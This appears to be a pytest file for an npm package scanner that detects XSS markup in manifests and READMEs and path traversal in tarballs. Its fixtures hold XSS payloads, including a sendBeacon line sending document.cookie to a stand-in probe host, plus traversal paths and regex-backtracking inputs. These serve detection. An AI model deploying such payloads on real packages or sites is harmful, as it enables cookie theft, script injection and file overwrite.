"""`npm.manifest.markup` and `npm.artifact.path-traversal` (step 4 M3, decision 0045) on inert
fixtures in the shape of the `@bebiks-*` registry probes. Hosts are `example.invalid`; nothing
is rendered, fetched or extracted to disk."""

import io
import json
import tarfile
import time
from typing import Any

import pytest

from kitsunox.core.models import PackageVersionRef, PublishInfo, Severity, VersionSnapshot
from kitsunox.ecosystems.npm.rules.artifact import RULES as ARTIFACT_RULES
from kitsunox.ecosystems.npm.rules.probes import (
    ManifestMarkup,
    PathTraversal,
    escapes,
    markup,
    script_url,
    without_code,
)
from kitsunox.util.archive import ArtifactTree, SkippedEntry, extract_tar_gz

BEACON = "new Image().src='https://probe.example.invalid/x'"


def snap(**manifest: Any) -> VersionSnapshot:
    return VersionSnapshot(
        ref=PackageVersionRef(ecosystem="npm", name="kx", version="1.0.0"),
        publish=PublishInfo(),
        manifest=manifest,
    )


def packed(**fields: Any) -> dict[str, bytes]:
    return {"package.json": json.dumps({"name": "kx", **fields}).encode()}


def markup_findings(manifest: dict[str, Any], files: dict[str, bytes]) -> list[str]:
    found = ManifestMarkup().evaluate_artifact(snap(**manifest), files)
    return [e.path or "" for f in found for e in f.evidence]


def test_rules_are_artifact_rules() -> None:
    ids = {rule.id for rule in ARTIFACT_RULES}
    assert {"npm.manifest.markup", "npm.artifact.path-traversal"} <= ids


@pytest.mark.parametrize(
    "url",
    [
        f"javascript:{BEACON}",
        f" \tJaVaScRiPt:{BEACON}",
        f"java\tscript:{BEACON}",
        f"\x0bjavascript:{BEACON}",
        "vbscript:msgbox(1)",
        "data:text/html,<script>1</script>",
        "java&#115;cript:alert(1)",
        "javascript:void(fetch('https://probe.example.invalid/'))",
    ],
)
def test_script_urls(url: str) -> None:
    assert script_url(url)


@pytest.mark.parametrize(
    "url",
    [
        "https://github.com/kx/kx",
        "git+https://github.com/kx/kx.git",
        "https://example.invalid/javascript:docs",
        "mailto:kx@example.invalid",
        "data:image/png;base64,AAAA",
        "javascript:void(0)",
        "javascript: void 0;",
        "javascript:",
    ],
)
def test_ordinary_urls(url: str) -> None:
    assert not script_url(url)


def test_xss_meta_probe_shape() -> None:
    # `@bebiks-npmweb-org/test-npm-xss-meta@1.0.0`: every link field and the text fields
    manifest = {
        "description": "probe <script>window.__X=1</script> end",
        "homepage": f"javascript:{BEACON}",
        "repository": {"type": "git", "url": f"javascript:{BEACON}"},
        "bugs": {"url": f"javascript:{BEACON}"},
        "funding": [{"url": f"javascript:{BEACON}"}],
        "keywords": ["<img src=x onerror=window.__K=1>", "safe"],
    }
    found = ManifestMarkup().evaluate_artifact(snap(**manifest), packed(**manifest))
    (finding,) = found
    assert finding.severity is Severity.MEDIUM and finding.weight == 3.0
    paths = [e.path for e in finding.evidence]
    assert paths == [
        "package.json:homepage",
        "package.json:repository.url",
        "package.json:bugs.url",
        "package.json:funding[0].url",
    ]
    assert "and 2 more" in finding.explanation


def test_author_and_contributor_urls() -> None:
    manifest = {
        "author": {"name": "kx", "url": f"javascript:{BEACON}"},
        "contributors": [{"name": "a", "url": f"javascript:{BEACON}"}],
    }
    assert markup_findings({}, packed(**manifest)) == [
        "package.json:author.url",
        "package.json:contributors[0].url",
    ]


def test_registry_metadata_is_read_too() -> None:
    # the website renders the registry's copy; a field only there still counts
    assert markup_findings({"homepage": f"javascript:{BEACON}"}, {}) == ["registry:homepage"]


def test_readme_field_rst_raw_html() -> None:
    # `@bebiks-npmreg-org/test-mxss-1@1.0.1`: a `.. raw:: html` block in the `readme` field
    readme = (
        'Probe\n=====\n\n.. raw:: html\n\n   <img src="https://probe.example.invalid/a" '
        f'onerror="{BEACON}">\n'
    )
    assert markup_findings({}, packed(readme=readme)) == ["package.json:readme"]


def test_root_readme_html_and_markdown() -> None:
    html_readme = (
        "<html><body><p>probe</p>\n"
        f'<a href="javascript:{BEACON}">link</a>\n'
        f'<iframe srcdoc="<script>{BEACON}</script>"></iframe></body></html>\n'
    ).encode()
    files = {**packed(), "README.html": html_readme}
    found = ManifestMarkup().evaluate_artifact(snap(), files)
    (evidence,) = found[0].evidence
    assert evidence.path == "README.html" and evidence.line_start == 2
    # `test-mxss-small@1.0.3`: raw HTML in README.md
    md = f'# Probe\n\n<p>x <img src=x onerror="{BEACON}"></p>\n'.encode()
    assert markup_findings({}, {**packed(), "README.md": md}) == ["README.md"]


@pytest.mark.parametrize(
    "text",
    [
        # documentation of a web library: markup in code, never rendered as HTML
        '```html\n<script src="https://cdn.example.invalid/kx.js"></script>\n'
        '<button onclick="kx.go()">Go</button>\n```\n',
        "Use `<img onerror=...>` handlers with care.\n",
        '    <script src="kx.js"></script>\n',
        "A loader for <script> tags and <iframe> elements.\n",
        "Works with React: <Button onClick={go}>Go</Button>\n",
        '<img src="https://badge.example.invalid/kx.svg" alt="badge">\n',
        "[docs](https://example.invalid/docs)\n",
        # a handler that changes only its own element (`vaporcss`)
        '<img src="/logo.svg" onerror="this.style.display = \'none\';">\n',
        "<img src='a.png' onerror='this.onerror=null;this.src=\"b.png\"'>\n",
        # a placeholder link that does nothing (`crossbit@0.0.1`)
        '<a href="javascript:void(0);"><img src="https://example.invalid/bar.png"></a>\n',
        "[menu](javascript:void(0)) and <a href='javascript:;'>x</a>\n",
        # a README embedding its project's widget (`@aitherium/awsh`)
        '<div id="w"></div> <script src="widget.js"></script>\n',
    ],
)
def test_documentation_is_not_markup(text: str) -> None:
    assert markup(without_code(text), readme=True) is None
    assert markup_findings({}, {**packed(description="kx"), "README.md": text.encode()}) == []


OWN = '<script src="https://cdn.jsdelivr.net/npm/kx@8.6.0/kx.full.js"></script>\n'
USAGE = (
    "<script>\n  const p = new Kx('#p', { src: 'a.opus' });\n  p.on('end', () => 1);\n</script>\n"
)


def readme_findings(text: str, name: str = "README.md") -> list[str]:
    return markup_findings({}, {**packed(), name: text.encode()})


def test_a_readme_showing_its_own_browser_build_is_not_markup() -> None:
    """`qplayjs@8.6.0`: its usage written as plain HTML instead of a fenced block."""
    assert readme_findings(f"# kx\n\n{OWN}{USAGE}") == []
    assert (
        readme_findings(f"# kx\n\n{OWN.replace('cdn.jsdelivr.net/npm', 'unpkg.com')}{USAGE}") == []
    )
    # the script alone, or beside another package's build, is still markup
    assert readme_findings(f"# kx\n\n{USAGE}") == ["README.md"]
    assert readme_findings(f"# kx\n\n{OWN.replace('kx@', 'kx-other@')}{USAGE}") == ["README.md"]
    assert readme_findings(f"# kx\n\n{OWN.replace('cdn.', 'cdn.example.')}{USAGE}") == ["README.md"]
    # an HTML readme is a page of its own; a manifest field has no use for either
    assert readme_findings(OWN + USAGE, "README.html") == ["README.html"]
    assert markup_findings({}, packed(description=OWN + USAGE)) == ["package.json:description"]


@pytest.mark.parametrize(
    "body",
    [
        BEACON,
        "fetch('https://probe.example.invalid/x')",
        "alert(1)",
        "top['al' + 'ert'](1)",
        "\\u0061lert(1)",
        "navigator.sendBeacon('https://probe.example.invalid/', document.cookie)",
        "location = 'https://probe.example.invalid/'",
        "document.write(document.title)",
    ],
)
def test_loading_its_own_build_excuses_no_probe(body: str) -> None:
    assert readme_findings(f"{OWN}{USAGE}<script>{body}</script>\n") == ["README.md"]
    assert readme_findings(f'{OWN}{USAGE}<img src=x onerror="{BEACON}">\n') == ["README.md"]


def test_a_script_source_counts_in_manifest_fields_only() -> None:
    text = '<script src="https://probe.example.invalid/x.js"></script>'
    assert markup(text) is not None and markup(text, readme=True) is None
    assert markup_findings({}, packed(description=f"kx {text}")) == ["package.json:description"]


def test_nested_readmes_are_not_read() -> None:
    files = {**packed(), "docs/README.html": f"<script>{BEACON}</script>".encode()}
    assert markup_findings({}, files) == []


def test_without_code_keeps_lines() -> None:
    text = "a\n```\n<script>x</script>\n```\nb `c` d\n"
    blanked = without_code(text)
    assert blanked.count("\n") == text.count("\n") and "<script>" not in blanked
    assert blanked.splitlines()[0] == "a"


@pytest.mark.parametrize(
    ("name", "escaping"),
    [
        ("package/../../../../tmp/x", True),
        ("/etc/cron.d/x", True),
        ("C:/Windows/x", True),
        ("package\\..\\..\\x", True),
        ("package/benign.txt\x00/../../x", True),
        ("package/README.md\x00.txt", False),
        ("package/back\\slash.txt", False),
    ],
)
def test_escapes(name: str, escaping: bool) -> None:
    assert escapes(name) is escaping


def _tarball(*members: tuple[str, bytes, dict[str, str] | None]) -> bytes:
    raw = io.BytesIO()
    with tarfile.open(fileobj=raw, mode="w:gz", format=tarfile.PAX_FORMAT) as tar:
        for name, data, pax in members:
            info = tarfile.TarInfo(name)
            info.size = len(data)
            if pax:
                info.pax_headers = pax
            tar.addfile(info, io.BytesIO(data))
    return raw.getvalue()


def test_pax_path_traversal_through_the_extractor() -> None:
    # `@bebiks-npmreg-org/test-tarlink-4b00a3@1.1.35`: a PAX `path` out of `package/`
    data = _tarball(
        ("package/package.json", b'{"name": "kx"}', None),
        ("package/benign.txt", b"probe", {"path": "package/../../../../tmp/kx-probe"}),
    )
    tree = extract_tar_gz(data, strip_components=1)
    assert "benign.txt" not in tree
    (finding,) = PathTraversal().evaluate_artifact(snap(), tree)
    assert finding.severity is Severity.HIGH and finding.weight == 5.0
    assert finding.evidence[0].snippet == "package/../../../../tmp/kx-probe"


def test_unsafe_but_not_escaping_paths_and_links_are_not_traversal() -> None:
    tree = ArtifactTree(
        files={"package.json": b"{}"},
        skipped=(
            SkippedEntry("package/README.md\x00.txt", "unsafe path"),
            SkippedEntry("package/back\\slash.txt", "unsafe path"),
            SkippedEntry("README.md", "hardlink -> package/target.txt"),
        ),
    )
    assert PathTraversal().evaluate_artifact(snap(), tree) == ()
    assert PathTraversal().evaluate_artifact(snap(), {"package.json": b"{}"}) == ()


def test_ordinary_tarball_has_no_probe_finding() -> None:
    data = _tarball(
        (
            "package/package.json",
            json.dumps({"name": "kx", "homepage": "https://x"}).encode(),
            None,
        ),
        ("package/README.md", b"# kx\n\n```html\n<script src=kx.js></script>\n```\n", None),
    )
    tree = extract_tar_gz(data, strip_components=1)
    assert ManifestMarkup().evaluate_artifact(snap(homepage="https://x"), tree) == ()
    assert PathTraversal().evaluate_artifact(snap(), tree) == ()


@pytest.mark.parametrize(
    "text",
    [
        "<img src=x onerror=\"this.src='y';fetch('https://probe.example.invalid/')\">",
        '<a href="javascript:void(fetch(1))">x</a>',
        "<img src=x onerror=alert(1)>",
    ],
)
def test_handlers_and_links_that_do_more_than_a_fallback(text: str) -> None:
    assert markup(text, readme=True) is not None


# Review of step 4 (2026-12-29): attacker-controlled readme and manifest text up to
# `MAX_TEXT_CHARS` made the code blanking and the tag patterns backtrack quadratically (a long
# backtick run with no newline, a long hyphenated tag name, many unclosed `<script` or
# `<iframe` tags): minutes of Stage 2 per text field. Each is linear now.

CRAFTED = 400 * 1024


@pytest.mark.parametrize(
    "text",
    [
        "`" * (CRAFTED // 2) + "a" * (CRAFTED // 2),
        "~~~" + "`" * CRAFTED,
        "<a" + "-a" * (CRAFTED // 2) + " script:",
        "<script" * (CRAFTED // 7),
        "<iframe " * (CRAFTED // 8),
        "<img " + " onaaaa" * (CRAFTED // 7) + " script:",
        "<a" + " on" + "a" * CRAFTED + " script:",
        '<script x="' * (CRAFTED // 11),
        (OWN + USAGE) * (CRAFTED // len(OWN + USAGE)),
        "<script" + " " * CRAFTED,
        OWN + "<script>" + "document " * (CRAFTED // 9) + "</script>",
    ],
)
def test_crafted_text_is_read_in_linear_time(text: str) -> None:
    start = time.monotonic()
    markup(without_code(text), readme=True, package="kx")
    markup(text)
    assert time.monotonic() - start < 3.0


def test_markup_under_a_list_item_is_rendered_not_code() -> None:
    # CommonMark: four spaces under `- usage` continue the list item, not a code block
    item = f'# kx\n\n- usage\n\n    <img src=x onerror="{BEACON}">\n'
    assert markup(without_code(item), readme=True) is not None
    numbered = f'1. usage\n    <img src=x onerror="{BEACON}">\n'
    assert markup(without_code(numbered), readme=True) is not None
    # code inside a list item is indented four past the item's content
    code = '- usage\n\n      <script src="kx.js"></script>\n      <img onerror="go()">\n'
    assert markup(without_code(code), readme=True) is None
    # after the list ends, an indented block is code again
    after = 'Intro\n\n- a\n\nText.\n\n    <img src=x onerror="go()">\n'
    assert markup(without_code(after), readme=True) is None


def test_a_quoted_angle_bracket_does_not_end_the_tag() -> None:
    assert markup(f'<img alt=">" src=x onerror="{BEACON}">', readme=True) is not None
    assert markup(f"<script data-x='<'>{BEACON}</script>", readme=True) is not None
    assert markup('<iframe title="<" srcdoc="<b>">', readme=True) is not None
